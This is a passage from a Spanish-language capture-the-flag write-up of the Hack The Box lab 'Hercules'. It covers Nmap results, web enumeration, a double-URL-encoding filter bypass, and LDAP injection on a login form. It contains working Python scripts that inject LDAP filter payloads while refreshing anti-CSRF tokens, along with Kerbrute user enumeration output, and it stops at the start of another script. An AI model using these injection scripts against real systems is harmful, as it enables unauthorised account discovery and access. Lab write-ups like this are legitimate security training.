| YXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIG+BggrBgEFBQcB
| AQSBsTCBrjCBqwYIKwYBBQUHMAKGgZ5sZGFwOi8vL0NOPUNBLUhFUkNVTEVTLENO
| PUFJQSxDTj1QdWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1D
| b25maWd1cmF0aW9uLERDPWhlcmN1bGVzLERDPWh0Yj9jQUNlcnRpZmljYXRlP2Jh
| c2U/b2JqZWN0Q2xhc3M9Y2VydGlmaWNhdGlvbkF1dGhvcml0eTBOBgkrBgEEAYI3
| GQIEQTA/oD0GCisGAQQBgjcZAgGgLwQtUy0xLTUtMjEtMTg4OTk2NjQ2MC0yNTk3
| MzgxOTUyLTk1ODU2MDcwMi0xMDAwMA0GCSqGSIb3DQEBCwUAA4IBAQBJa2tJJ858
| GlpmIV2o2+YUT5n6lo0yDeUGoztH1CrrmXx+C3ZW4bUiwBkaf6wuQ4qZu7l+CaNI
| BAc0olRfy3k1S/fqNA3/01zXAA5R6SEdnNF5lLnro+EeVEqkZPnOYlLQ8odePQZI
| UbtT8j88LMpEwfOGhU1J7XWz2tyaXHpiYAvh5VasrQ6ShaujhwJ0xew6WFWAlyf5
| jOSfPSp0lAto9gZ6UBSxq9MmEYnMVNmrzI25TRv9VDdQtm4zTomyQNZGI0ZFCC5+
| weJ32eUtncGAx7fSH/ahL93i7dzYkJmvV2mvs6p/pQqJ6vUuD6Fd7C9G+QycGvtZ
| hbT8cUHZnukR
|_-----END CERTIFICATE-----
5986/tcp  open  ssl/wsmans?   syn-ack ttl 127
|_ssl-date: TLS randomness does not represent time
| tls-alpn: 
|   h2
|_  http/1.1
| ssl-cert: Subject: commonName=dc.hercules.htb
| Subject Alternative Name: DNS:dc.hercules.htb, DNS:hercules.htb, DNS:HERCULES
| Issuer: commonName=CA-HERCULES/domainComponent=hercules
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2024-12-04T01:34:52
| Not valid after:  2034-12-02T01:34:52
| MD5:     4555 8812 ecf9 9677 afc2 1897 9f20 766b
| SHA-1:   eed0 eb69 2903 5bf6 a32a 5f5b 58a0 7b86 1868 6035
| SHA-256: 5c35 6244 2719 90b4 4cca 1d9e ac0e a71a b4cf c999 2df7 a279 1a87 feb3 d16b 49bf
| -----BEGIN CERTIFICATE-----
| MIIGBTCCBO2gAwIBAgITfQAAAAJciQ7uO5Kg2wAAAAAAAjANBgkqhkiG9w0BAQsF
| ADBFMRMwEQYKCZImiZPyLGQBGRYDaHRiMRgwFgYKCZImiZPyLGQBGRYIaGVyY3Vs
| ZXMxFDASBgNVBAMTC0NBLUhFUkNVTEVTMB4XDTI0MTIwNDAxMzQ1MloXDTM0MTIw
| MjAxMzQ1MlowGjEYMBYGA1UEAxMPZGMuaGVyY3VsZXMuaHRiMIIBIjANBgkqhkiG
| 9w0BAQEFAAOCAQ8AMIIBCgKCAQEArFWlB9u1HEAgHmH0Qo9j6UhBnbdHxbTOg7Im
| yQA7mH+9VblYauvlzO6oO+MX9MtujCn576+1AgmxEM0jMDi6C2c1uHVqTRHTQrVq
| tiNy2Rg1wrBKCDBt5MwLNagI4hXOs1b2GrIEtJ6O8wubKYXsPpE8QgUH1ZBpXFvM
| NBIA93U68K9EMazhTwLDyjtg0KdiqCwdWJ3tl2NbtwOA6MMLXCrPmlhgKqwIuGq7
| JdwfpdtiarosLpTd/ZnYOgYHjL9R9PczNy83hyLDkSp4/w3bAEGVVahGLOCfrDYP
| WSZPTci+PQV91tOXDelWg0pPUmtat2asVu2QRvK9KnMA3yTNsQIDAQABo4IDFzCC
| AxMwPgYJKwYBBAGCNxUHBDEwLwYnKwYBBAGCNxUIhcWnfITr0X6EoYkdgs7RaYKB
| iFqBd6KOvhGJ+u9WAgFkAgEHMDIGA1UdJQQrMCkGCCsGAQUFBwMCBggrBgEFBQcD
| AQYKKwYBBAGCNxQCAgYHKwYBBQIDBTAOBgNVHQ8BAf8EBAMCBaAwQAYJKwYBBAGC
| NxUKBDMwMTAKBggrBgEFBQcDAjAKBggrBgEFBQcDATAMBgorBgEEAYI3FAICMAkG
| BysGAQUCAwUwHQYDVR0OBBYEFFg+qJRRlxY0pnopuFcbwo+8t2Q+MDIGA1UdEQQr
| MCmCD2RjLmhlcmN1bGVzLmh0YoIMaGVyY3VsZXMuaHRigghIRVJDVUxFUzAfBgNV
| HSMEGDAWgBSMF4aDLPX9I+rwW+ARhYXYhQ9DezCBxQYDVR0fBIG9MIG6MIG3oIG0
| oIGxhoGubGRhcDovLy9DTj1DQS1IRVJDVUxFUyxDTj1kYyxDTj1DRFAsQ049UHVi
| bGljJTIwS2V5JTIwU2VydmljZXMsQ049U2VydmljZXMsQ049Q29uZmlndXJhdGlv
| bixEQz1oZXJjdWxlcyxEQz1odGI/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlzdD9i
| YXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIG+BggrBgEFBQcB
| AQSBsTCBrjCBqwYIKwYBBQUHMAKGgZ5sZGFwOi8vL0NOPUNBLUhFUkNVTEVTLENO
| PUFJQSxDTj1QdWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1D
| b25maWd1cmF0aW9uLERDPWhlcmN1bGVzLERDPWh0Yj9jQUNlcnRpZmljYXRlP2Jh
| c2U/b2JqZWN0Q2xhc3M9Y2VydGlmaWNhdGlvbkF1dGhvcml0eTBOBgkrBgEEAYI3
| GQIEQTA/oD0GCisGAQQBgjcZAgGgLwQtUy0xLTUtMjEtMTg4OTk2NjQ2MC0yNTk3
| MzgxOTUyLTk1ODU2MDcwMi0xMDAwMA0GCSqGSIb3DQEBCwUAA4IBAQBJa2tJJ858
| GlpmIV2o2+YUT5n6lo0yDeUGoztH1CrrmXx+C3ZW4bUiwBkaf6wuQ4qZu7l+CaNI
| BAc0olRfy3k1S/fqNA3/01zXAA5R6SEdnNF5lLnro+EeVEqkZPnOYlLQ8odePQZI
| UbtT8j88LMpEwfOGhU1J7XWz2tyaXHpiYAvh5VasrQ6ShaujhwJ0xew6WFWAlyf5
| jOSfPSp0lAto9gZ6UBSxq9MmEYnMVNmrzI25TRv9VDdQtm4zTomyQNZGI0ZFCC5+
| weJ32eUtncGAx7fSH/ahL93i7dzYkJmvV2mvs6p/pQqJ6vUuD6Fd7C9G+QycGvtZ
| hbT8cUHZnukR
|_-----END CERTIFICATE-----
9389/tcp  open  mc-nmf        syn-ack ttl 127 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49667/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
57588/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
64491/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
65030/tcp open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
65037/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: 0s
| smb2-time: 
|   date: 2026-12-13T20:49:35
|_  start_date: N/A
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 63412/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 2 (port 19484/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 3 (port 4307/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|   Check 4 (port 27358/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required

Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Sun Dec 13 21:49:55 2026 -- 1 IP address (1 host up) scanned in 102.80 seconds
```
Los resultados obtenidos durante la fase de enumeración de servicios evidenciaron una superficie de exposición característica de una infraestructura Microsoft Active Directory, con múltiples componentes asociados a la prestación de servicios de directorio, autenticación centralizada y administración remota. La identificación de Kerberos sobre el puerto TCP/88, conjuntamente con los servicios LDAP y LDAPS expuestos en los puertos TCP/389 y TCP/636, así como las interfaces de catálogo global accesibles mediante TCP/3268 y TCP/3269, permitió establecer una correspondencia funcional con la arquitectura de un controlador de dominio. Esta caracterización se vio reforzada por la presencia de SMB sobre TCP/445, RPC Endpoint Mapper sobre TCP/135 y Active Directory Web Services (ADWS) sobre TCP/9389, cuya concurrencia resulta coherente con las funciones de administración y comunicación propias de un entorno de directorio corporativo.

Entre los servicios identificados, adquirieron especial relevancia los puntos de exposición HTTP y HTTPS, asociados a una instancia de Internet Information Services (IIS) accesible mediante los puertos TCP/80 y TCP/443, respectivamente. Asimismo, se constató la disponibilidad del servicio Windows Remote Management (WinRM) sobre TCP/5986, correspondiente al transporte HTTPS, en contraposición al puerto TCP/5985 habitualmente utilizado para comunicaciones HTTP. Esta configuración evidenciaba la exposición de un canal de administración remota cifrado, aunque su identificación no permitía determinar, por sí sola, la existencia de restricciones adicionales sobre otros mecanismos de conexión.

La información recopilada mediante Nmap permitió identificar el dominio hercules.htb y el nombre de host dc.hercules.htb, asociado al controlador de dominio objeto de análisis. Con el propósito de garantizar una resolución nominal consistente durante las sucesivas actividades de reconocimiento, se procedió a incorporar las correspondencias pertinentes al fichero local /etc/hosts, evitando así posibles dependencias de mecanismos externos de resolución DNS.

<img src="assets/1.png">

<p align="center"><strong><u>HTTP</u></strong></p>

Posteriormente, se inició la inspección de la superficie web expuesta. El acceso inicial al servicio HTTP, disponible en el puerto TCP/80, desencadenó una redirección hacia https://hercules.htb, donde se identificó una interfaz web de presentación corporativa correspondiente a una entidad denominada Hercules. 

<img src="assets/2.png">

El examen de los distintos elementos publicados permitió localizar, dentro de la sección de contacto, una dirección de correo electrónico cuyo dominio coincidía con hercules.htb, proporcionando un elemento adicional de corroboración respecto de la información previamente obtenida durante la enumeración de red.

<img src="assets/3.png">

Con objeto de ampliar el conocimiento sobre la estructura de recursos accesibles y detectar posibles puntos de entrada no identificados mediante la navegación convencional, se efectuó una enumeración de rutas y directorios web utilizando Gobuster. Los resultados revelaron diversas ubicaciones de interés, entre las que destacaron especialmente los recursos /login y /home, cuya relación funcional justificaba un análisis más pormenorizado de los mecanismos de control de acceso implementados por la aplicación.

<img src="assets/4.png">

La solicitud directa del recurso /home provocó una redirección automática hacia /login, comportamiento compatible con la existencia de un mecanismo de autenticación previo al acceso a determinadas funcionalidades. 

<img src="assets/5.png">

La inspección de esta última ruta permitió identificar una interfaz de autenticación basada en credenciales, junto con un aviso relativo a la aplicación de restricciones sobre la frecuencia de las solicitudes de inicio de sesión. Este elemento sugería la implementación de un mecanismo de limitación de intentos (rate limiting), circunstancia relevante para evaluar la viabilidad de eventuales procedimientos de comprobación sistemática de credenciales y las restricciones operativas asociadas.

<img src="assets/6.png">

Ante la ausencia inicial de identificadores de usuario y credenciales válidas, se realizaron comprobaciones puntuales mediante combinaciones de autenticación predeterminadas, concretamente admin:admin y root:root, sin obtener resultados satisfactorios. La imposibilidad de autenticar dichas combinaciones descartó su validez en las condiciones observadas, sin permitir inferir la inexistencia de otras credenciales débiles, reutilizadas o susceptibles de compromiso mediante vectores alternativos.

<p align="center"><strong><u>Foothold</u></strong></p>

Con el propósito de profundizar en el análisis de los mecanismos de autenticación implementados por la aplicación web, se procedió a interceptar y examinar las solicitudes HTTP asociadas al formulario de inicio de sesión mediante Burp Suite. Esta aproximación permitió estudiar la estructura de los parámetros transmitidos al servidor, así como evaluar el comportamiento de la aplicación frente a entradas deliberadamente manipuladas. Durante la inspección del código fuente de la página se identificó una expresión regular destinada a restringir los caracteres admisibles en el campo correspondiente al identificador de usuario, circunstancia que motivó un análisis específico de los mecanismos de validación y normalización de las entradas.

<img src="assets/7.png">

Las primeras comprobaciones, efectuadas mediante cadenas de prueba asociadas a técnicas convencionales de inyección SQL, fueron rechazadas por el mecanismo de validación, que devolvía sistemáticamente el mensaje «Invalid Username». No obstante, el examen de las restricciones impuestas por la expresión regular permitió advertir que el carácter de porcentaje (%) no figuraba entre los elementos explícitamente bloqueados. Esta particularidad planteó la posibilidad de introducir caracteres restringidos mediante representaciones codificadas, aprovechando eventuales discrepancias entre las operaciones de validación y decodificación efectuadas durante el procesamiento de las solicitudes.

A partir de esta observación, se evaluó el comportamiento del formulario frente a entradas sometidas a distintos niveles de codificación URL. Mientras que las representaciones codificadas una única vez continuaban siendo rechazadas, la aplicación admitía determinadas cadenas sometidas a una doble codificación URL, devolviendo el mensaje ordinario asociado a un intento de autenticación fallido. Esta divergencia permitió constatar que el mecanismo de filtrado podía ser eludido bajo determinadas condiciones de codificación, lo que evidenciaba una discrepancia relevante entre la representación de los datos sometida a validación y su posterior interpretación durante el procesamiento de la solicitud.

<img src="assets/8.png">

Aunque las comprobaciones iniciales no proporcionaron evidencias suficientes para acreditar una vulnerabilidad de inyección SQL, el comportamiento identificado justificó ampliar el análisis hacia otras posibles interpretaciones de los caracteres especiales introducidos en el parámetro de usuario. Con este objetivo, se desarrolló un procedimiento automatizado de evaluación diferencial basado en un repertorio de caracteres especiales, cuyas representaciones fueron transformadas mediante un script de Python para aplicar la doble codificación URL necesaria para superar las restricciones previamente identificadas.

```python
from pathlib import Path
from urllib.parse import quote

def double_url_encode() -> None:
    input_path = Path("/usr/share/wordlists/seclists/Fuzzing/special-chars.txt")
    output_path = Path("special-character.txt")

    if not input_path.exists():
        print(f"Error: No se encuentra el archivo {input_path}")
        return

    with(
        input_path.open("r", encoding='utf-8', errors="ignore") as infile,
        output_path.open("w", encoding='utf-8', errors="ignore") as outfile,
    ):
        for line in infile.read().splitlines():
            if line:
                outfile.write(f"{quote(quote(line, safe=''), safe='')}\n")

if __name__ == '__main__':
    double_url_encode()
```

Para instrumentar las pruebas, se almacenó una solicitud de autenticación previamente interceptada mediante Burp Suite en el fichero login.req, sustituyendo el valor del parámetro correspondiente al nombre de usuario por el marcador FUZZ. Esta modificación permitió utilizar la solicitud como plantilla para su posterior procesamiento mediante ffuf, automatizando la sustitución del parámetro por los distintos elementos del repertorio y facilitando la comparación sistemática de las respuestas generadas por la aplicación.

<img src="assets/9.png">

La ejecución de las comprobaciones automatizadas volvió a evidenciar la existencia de restricciones sobre la frecuencia de los intentos de autenticación. Pese a esta limitación, el análisis comparativo permitió identificar un subconjunto de caracteres cuyo procesamiento producía respuestas diferenciadas respecto del comportamiento predominante. En particular, los caracteres ~, * y ( presentaron resultados suficientemente singulares como para justificar un examen individualizado de sus efectos sobre la lógica de validación y autenticación.

```text
┌──(usuario㉿kali)-[~/HTB/Hercules/content]
└─$ ffuf -request login.req -u https://hercules.htb/login -w special-character.txt -p 2 -t 1

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.3.0
________________________________________________

 :: Method           : POST
 :: URL              : https://hercules.htb/login
 :: Wordlist         : FUZZ: /home/usuario/HTB/Hercules/content/special-character.txt
 :: Header           : Sec-Fetch-Dest: document
 :: Header           : Sec-Fetch-Mode: navigate
 :: Header           : Te: trailers
 :: Header           : Host: hercules.htb
 :: Header           : Referer: https://hercules.htb/Login
 :: Header           : Accept-Language: es-ES,es;q=0.9,en-US;q=0.8,en;q=0.7
 :: Header           : Upgrade-Insecure-Requests: 1
 :: Header           : Sec-Fetch-Site: same-origin
 :: Header           : Priority: u=0, i
 :: Header           : Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
 :: Header           : Origin: https://hercules.htb
 :: Header           : Sec-Fetch-User: ?1
 :: Header           : Cookie: __RequestVerificationToken=tRGr88SPeoah_JZgvv4fi5kMjDVFbL-0yHtiKUj29LAMUU5XdcTjPUGvhxqC19SFTmB9OE1yxE95txxKRAHDKcede7RM0SzVJ0q11m_RmgU1
 :: Header           : User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
 :: Header           : Accept-Encoding: gzip, deflate, br
 :: Header           : Content-Type: application/x-www-form-urlencoded
 :: Data             : __RequestVerificationToken=KuUupmVwnIVQatpFzZ3PN5YVxNy8OfC8QbDjFtYB9weC9-C0PjGk8amj7u6I7cdlhwbsrEeF9bmuAynW6tXM0kNq5jjcje0YIwz0HKb9HbY1&Username=FUZZ&Password=admin&RememberMe=false
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 1
 :: Delay            : 2.00 seconds
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

~                       [Status: 200, Size: 3350, Words: 932, Lines: 55, Duration: 52ms]
%2521                   [Status: 200, Size: 3311, Words: 931, Lines: 55, Duration: 130ms]
%2540                   [Status: 200, Size: 3311, Words: 931, Lines: 55, Duration: 66ms]
%2523                   [Status: 200, Size: 3311, Words: 931, Lines: 55, Duration: 63ms]
%2524                   [Status: 200, Size: 3311, Words: 931, Lines: 55, Duration: 65ms]
%2525                   [Status: 200, Size: 3311, Words: 931, Lines: 55, Duration: 63ms]
%255E                   [Status: 200, Size: 3311, Words: 931, Lines: 55, Duration: 62ms]
%2526                   [Status: 200, Size: 3311, Words: 931, Lines: 55, Duration: 61ms]
%252A                   [Status: 200, Size: 3310, Words: 931, Lines: 55, Duration: 66ms]
%2528                   [Status: 200, Size: 3213, Words: 927, Lines: 54, Duration: 67ms]
%252F                   [Status: 200, Size: 3311, Words: 931, Lines: 55, Duration: 67ms]
%253F                   [Status: 200, Size: 3311, Words: 931, Lines: 55, Duration: 63ms]
%253B                   [Status: 200, Size: 3311, Words: 931, Lines: 55, Duration: 62ms]
%253A                   [Status: 200, Size: 3311, Words: 931, Lines: 55, Duration: 112ms]
%2527                   [Status: 200, Size: 3311, Words: 931, Lines: 55, Duration: 68ms]
%2522                   [Status: 200, Size: 3311, Words: 931, Lines: 55, Duration: 65ms]
%253C                   [Status: 200, Size: 3311, Words: 931, Lines: 55, Duration: 67ms]
%253E                   [Status: 200, Size: 3311, Words: 931, Lines: 55, Duration: 92ms]
:: Progress: [32/32] :: Job [1/1] :: 0 req/sec :: Duration: [0:01:06] :: Errors: 0 ::
```

El carácter de virgulilla (~) provocaba el rechazo de la entrada mediante el mensaje «Invalid Username», lo que indicaba que continuaba siendo reconocido como un elemento no admisible por el mecanismo de filtrado. Por el contrario, la introducción del asterisco (*) desencadenaba una respuesta distinta de la notificación convencional «Invalid login attempt», observada durante los intentos de autenticación fallidos. Esta alteración sugería que el carácter estaba siendo admitido y procesado de forma diferenciada por alguno de los componentes responsables de evaluar la solicitud.

Por su parte, la introducción del paréntesis de apertura ocasionaba un comportamiento igualmente anómalo, caracterizado por la ausencia de un mensaje explícito de error o rechazo. Esta respuesta silenciosa contrastaba tanto con el tratamiento de los caracteres bloqueados como con el flujo ordinario de autenticación, lo que apuntaba a una posible alteración del procesamiento interno de la entrada.

<img src="assets/10.png">

La correlación de estas observaciones permitió formular una hipótesis de especial relevancia: la posible existencia de una vulnerabilidad de inyección LDAP en el mecanismo de autenticación. Esta hipótesis encontraba sustento en la significación sintáctica de los caracteres identificados dentro de las expresiones de filtrado LDAP, particularmente el asterisco, utilizado como carácter comodín en determinadas condiciones de búsqueda, y el paréntesis de apertura, empleado en la delimitación estructural de los filtros. La generación de respuestas divergentes ante su introducción resultaba compatible con una eventual incorporación insuficientemente neutralizada de datos controlados por el usuario a expresiones de consulta LDAP.

<p align="center"><strong><u>Ratelimit Bypass & LDAP Injection</u></strong></p>

La identificación de indicios compatibles con una vulnerabilidad de inyección LDAP motivó la profundización en los mecanismos de autenticación y en las restricciones operativas impuestas por la aplicación. La eventual explotación de este vector requería efectuar múltiples consultas sucesivas para inferir progresivamente la información almacenada en el servicio de directorio, circunstancia que situaba las limitaciones de frecuencia previamente observadas entre los principales condicionantes técnicos de la investigación. En consecuencia, se procedió a examinar los elementos responsables de preservar la integridad de las solicitudes de autenticación y su posible relación con los mecanismos de control de sesiones.

Durante el análisis de las peticiones HTTP interceptadas se identificó el parámetro __RequestVerificationToken, incorporado al formulario de autenticación. Su presencia resultaba coherente con la utilización de mecanismos antifalsificación destinados a mitigar ataques de tipo Cross-Site Request Forgery (CSRF), mediante la validación de información asociada al contexto de la solicitud. La manipulación deliberada de dicho parámetro provocó una respuesta HTTP 500 Internal Server Error, comportamiento que evidenciaba una alteración del procesamiento ordinario de la petición, aunque no permitía establecer de manera concluyente si el rechazo procedía exclusivamente de la validación antifalsificación o de una excepción interna desencadenada durante su tratamiento.

<img src="assets/11.png">

El análisis del mecanismo permitió distinguir entre la información de sesión transmitida mediante la cabecera HTTP Cookie y el valor antifalsificación incorporado al cuerpo de la solicitud. En implementaciones basadas en ASP.NET, estos elementos pueden intervenir conjuntamente en la verificación de la legitimidad de las peticiones, de modo que la modificación aislada del token no constituye necesariamente una vía válida para superar los controles establecidos. 

Las comprobaciones posteriores permitieron observar que el establecimiento de una nueva sesión y el acceso al formulario de autenticación proporcionaban información renovada de sesión y validación. Esta circunstancia resultó relevante para comprender las dependencias existentes entre los valores suministrados por el servidor y los parámetros que debían acompañar a las solicitudes posteriores. La conservación de dicha correspondencia constituía un requisito para reproducir adecuadamente el comportamiento de un cliente legítimo durante las pruebas de autenticación.

A partir de estas observaciones, se desarrolló un procedimiento de análisis automatizado mediante Python, orientado a gestionar el contexto de sesión, interpretar las respuestas del servidor y facilitar la evaluación diferencial de los parámetros susceptibles de inyección LDAP. La herramienta incorporaba una interfaz interactiva desde la que podían examinarse distintos atributos del directorio y analizarse las variaciones producidas durante las consultas. Esta instrumentación permitió sistematizar las comprobaciones y reducir la intervención manual necesaria para interpretar los resultados obtenidos.

```python
from urllib.parse import quote
import requests, urllib3
from bs4 import BeautifulSoup
import traceback
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class LdapAttribute():
    def __init__(self):
        self.session = None

    def get_token_and_cookie(self):
        try:
            #<input name="__RequestVerificationToken" type="hidden" value="zyD3lBY3vKF_aBeqcF5G6sC-hl_uBxumwcI6bbs34sI96pac23_ry1jWRcTpiEPj9jZXb7BO0asugh4OEfTUarjkAa7_HJa4pw_BGdVJEEY1" />    
            self.session = requests.Session()
            response = self.session.get(url='https://hercules.htb/login', verify=False, timeout=5)

            soup = BeautifulSoup(response.text, 'html.parser')
            tag = soup.find("input", {"name": "__RequestVerificationToken"})

            if tag and tag.has_attr("value"):
                return tag.get("value"), self.session.cookies.get("__RequestVerificationToken")
        except requests.exceptions.RequestException as e:
            print(f"Error en las peticiones web {e}")
        except Exception as e:
            traceback.print_exc()
        return None

    def request_ldap_attribute(self):
        print("[+] Obteniendo atributos LDAP:")
        with open("ldap_attribute.txt", "r") as fields:
            for field in fields.read().splitlines():
                payload = quote(f"*)({field}=*")
                data = self.get_token_and_cookie()
                if data is not None:
                    data_post = {
                        "__RequestVerificationToken": data[0],
                        "Username": payload,
                        "Password": "test"
                    }
                    cookie = {"__RequestVerificationToken":data[1]}
                    r = self.session.post(url="https://hercules.htb/Login", cookies=cookie, data=data_post, verify=False)
                    if("Login attempt failed" in r.text):
                        print(field)

if __name__ == '__main__':
    try:
        ldap = LdapAttribute()
        ldap.request_ldap_attribute()
    except requests.exceptions.RequestException as e:
        print(f"Error en las peticiones web")
    except KeyboardInterrupt as e:
        print("[+] Saliendo...")
    except Exception as e:
        traceback.print_exc()
```

La evaluación inicial se efectuó sobre un repertorio acotado de nombres de atributos habitualmente presentes en directorios LDAP. El propósito consistía en determinar qué propiedades podían ser referenciadas a través del punto de inyección y cuáles proporcionaban respuestas susceptibles de revelar información sobre los objetos almacenados. Los resultados permitieron identificar atributos de interés para la caracterización de las identidades gestionadas por el dominio, estableciendo una base técnica para profundizar en la enumeración de información asociada a las cuentas de usuario.

<img src="assets/12.png">

Con objeto de incrementar la cobertura de la enumeración, se procedió a generar un repertorio ampliado de posibles identificadores a partir de los nombres previamente recopilados. Mediante una instrucción automatizada se construyeron veintiséis variantes por cada identificador base, incorporando sucesivamente los sufijos comprendidos entre .a y .z. El conjunto resultante se almacenó en un fichero local para su posterior utilización en las comprobaciones de existencia de cuentas, favoreciendo una exploración más sistemática de las convenciones de nomenclatura observadas.

```bash
#!/bin/bash

ENTRADA="/usr/share/wordlists/seclists/Usernames/Names/names.txt"
SALIDA="resultado.txt"
> "$SALIDA"

while IFS= read -r nombre || [ -n "$nombre" ]; do
    # Generar nombre.a hasta nombre.z
    for letra in {a..z}; do
        echo "${nombre}.${letra}" >> "$SALIDA"
    done
done < "$ENTRADA"
echo "Combinaciones guardadas en $SALIDA"
```

Paralelamente, se amplió el reconocimiento del dominio mediante consultas al servicio de autenticación Kerberos. Para ello, se utilizó Kerbrute, herramienta que permite contrastar identificadores de usuario frente al centro de distribución de claves Kerberos (Key Distribution Center, KDC) mediante solicitudes de autenticación inicial de tipo AS-REQ. El análisis de las respuestas proporcionadas por el controlador de dominio permitió discriminar determinados identificadores reconocidos por el servicio sin necesidad de disponer previamente de sus contraseñas.

Esta actividad permitió identificar múltiples cuentas válidas, entre ellas diversas variantes de identificadores administrativos, una cuenta asociada a funciones de auditoría y el usuario will.s. La confirmación de su existencia amplió el conocimiento sobre la estructura nominal de las identidades del dominio y proporcionó referencias adicionales para evaluar la exposición de los mecanismos de autenticación. Asimismo, estos resultados permitían considerar la pertinencia de comprobaciones posteriores relacionadas con técnicas como AS-REP Roasting, Kerberoasting y password spraying, cuya aplicabilidad efectiva dependería de las propiedades de las cuentas, la configuración de los servicios y las restricciones de seguridad existentes.

```text
❯ ./kerbrute_linux_amd64 userenum --dc 10.129.242.196 -d hercules.htb 'resultado.txt' -t 100

    __             __               __     
   / /_____  _____/ /_  _______  __/ /____ 
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/                                        

Version: v1.0.3 (9dad6e1) - 12/26/26 - Ronnie Flathers @ropnop

2026/12/26 18:11:11 >  Using KDC(s):
2026/12/26 18:11:11 >  	10.129.242.196:88

2026/12/26 18:11:14 >  [+] VALID USERNAME:	adriana.i@hercules.htb
2026/12/26 18:11:26 >  [+] VALID USERNAME:	angelo.o@hercules.htb
2026/12/26 18:11:33 >  [+] VALID USERNAME:	ashley.b@hercules.htb
2026/12/26 18:11:47 >  [+] VALID USERNAME:	bob.w@hercules.htb
2026/12/26 18:11:55 >  [+] VALID USERNAME:	camilla.b@hercules.htb
2026/12/26 18:12:09 >  [+] VALID USERNAME:	clarissa.c@hercules.htb
2026/12/26 18:12:46 >  [+] VALID USERNAME:	elijah.m@hercules.htb
2026/12/26 18:13:02 >  [+] VALID USERNAME:	fiona.c@hercules.htb
2026/12/26 18:13:20 >  [+] VALID USERNAME:	harris.d@hercules.htb
2026/12/26 18:13:20 >  [+] VALID USERNAME:	heather.s@hercules.htb
2026/12/26 18:13:33 >  [+] VALID USERNAME:	jacob.b@hercules.htb
2026/12/26 18:13:40 >  [+] VALID USERNAME:	jennifer.a@hercules.htb
2026/12/26 18:13:41 >  [+] VALID USERNAME:	jessica.e@hercules.htb
2026/12/26 18:13:43 >  [+] VALID USERNAME:	joel.c@hercules.htb
2026/12/26 18:13:44 >  [+] VALID USERNAME:	johanna.f@hercules.htb
2026/12/26 18:13:44 >  [+] VALID USERNAME:	johnathan.j@hercules.htb
2026/12/26 18:13:57 >  [+] VALID USERNAME:	ken.w@hercules.htb
2026/12/26 18:14:30 >  [+] VALID USERNAME:	mark.s@hercules.htb
2026/12/26 18:14:42 >  [+] VALID USERNAME:	mikayla.a@hercules.htb
2026/12/26 18:14:52 >  [+] VALID USERNAME:	natalie.a@hercules.htb
2026/12/26 18:14:52 >  [+] VALID USERNAME:	nate.h@hercules.htb
2026/12/26 18:15:07 >  [+] VALID USERNAME:	patrick.s@hercules.htb
2026/12/26 18:15:16 >  [+] VALID USERNAME:	ramona.l@hercules.htb
2026/12/26 18:15:18 >  [+] VALID USERNAME:	ray.n@hercules.htb
2026/12/26 18:15:20 >  [+] VALID USERNAME:	rene.s@hercules.htb
2026/12/26 18:15:20 >  [+] VALID USERNAME:	rené.s@hercules.htb
2026/12/26 18:15:38 >  [+] VALID USERNAME:	shae.j@hercules.htb
2026/12/26 18:15:48 >  [+] VALID USERNAME:	stephanie.w@hercules.htb
2026/12/26 18:15:48 >  [+] VALID USERNAME:	stephen.m@hercules.htb
2026/12/26 18:15:54 >  [+] VALID USERNAME:	tanya.r@hercules.htb
2026/12/26 18:16:00 >  [+] VALID USERNAME:	tish.c@hercules.htb
2026/12/26 18:16:09 >  [+] VALID USERNAME:	vincent.g@hercules.htb
2026/12/26 18:16:13 >  [+] VALID USERNAME:	will.s@hercules.htb
2026/12/26 18:16:21 >  [+] VALID USERNAME:	zeke.s@hercules.htb
2026/12/26 18:16:23 >  Done! Tested 558220 usernames (34 valid) in 312.079 seconds
```

Una vez identificados los atributos LDAP de interés y recopiladas nuevas referencias sobre las identidades existentes, se amplió la funcionalidad de la herramienta desarrollada en Python para facilitar el análisis individualizado de los valores asociados a dichos atributos. El procedimiento permitió examinar progresivamente la información accesible a través del comportamiento diferencial del punto de inyección, posibilitando la reconstrucción de determinados valores mediante la correlación de las respuestas obtenidas.

```python
from urllib.parse import quote
from bs4 import BeautifulSoup
import requests, urllib3, string
from ldap3.utils.conv import escape_filter_chars
